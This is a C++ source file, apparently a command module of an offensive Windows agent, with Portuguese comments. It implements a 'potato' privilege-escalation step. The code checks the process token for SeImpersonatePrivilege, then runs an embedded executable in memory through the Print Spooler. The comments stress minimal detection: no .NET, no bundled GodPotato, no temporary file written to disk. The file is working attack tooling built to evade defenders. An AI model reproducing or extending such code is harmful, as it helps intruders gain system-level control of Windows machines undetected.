// language: C++, file: potato.cpp, target: Windows x64
// Comando "potato": helper do Spooler mapeado em memoria (module_loader).
// Sem fallback DCOM/.NET: decisao de menor deteccao — o agente nao embute
// GodPotato, nao usa .NET e nao grava EXE temporario em nenhum cenario.
#include "potato.h"

#include <windows.h>

#include <string>
#include <vector>

#include "module_loader.h"
#include "potato_blob.h"

namespace {

bool tem_impersonate() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;
    BYTE buffer[4096] = {};
    DWORD tam = 0;
    bool achou = false;
    if (GetTokenInformation(token, TokenPrivileges, buffer, sizeof(buffer), &tam)) {
        auto* tp = reinterpret_cast<TOKEN_PRIVILEGES*>(buffer);
        for (DWORD i = 0; i < tp->PrivilegeCount; ++i) {
            wchar_t nome[128] = {};
            DWORD n = 128;
            if (LookupPrivilegeNameW(nullptr, &tp->Privileges[i].Luid, nome, &n) &&
                _wcsicmp(nome, L"SeImpersonatePrivilege") == 0) {
                achou = true;
                break;
            }
        }
    }
    CloseHandle(token);
    return achou;
}

}  // namespace

std::string op_potato() {
    if (!tem_impersonate()) {
        return "{\"ok\":false,\"error\":\"sem SeImpersonate\"}";
    }
    const std::vector<unsigned char> imagem(kPotatoExe, kPotatoExe + kPotatoExeSize);
    const module_result r = load_module_image(imagem, "ModuleMain");
    if (r.ok && !r.output.empty()) return r.output;
    return "{\"ok\":false,\"error\":\"spooler nao respondeu (sem fallback DCOM)\"}";
}
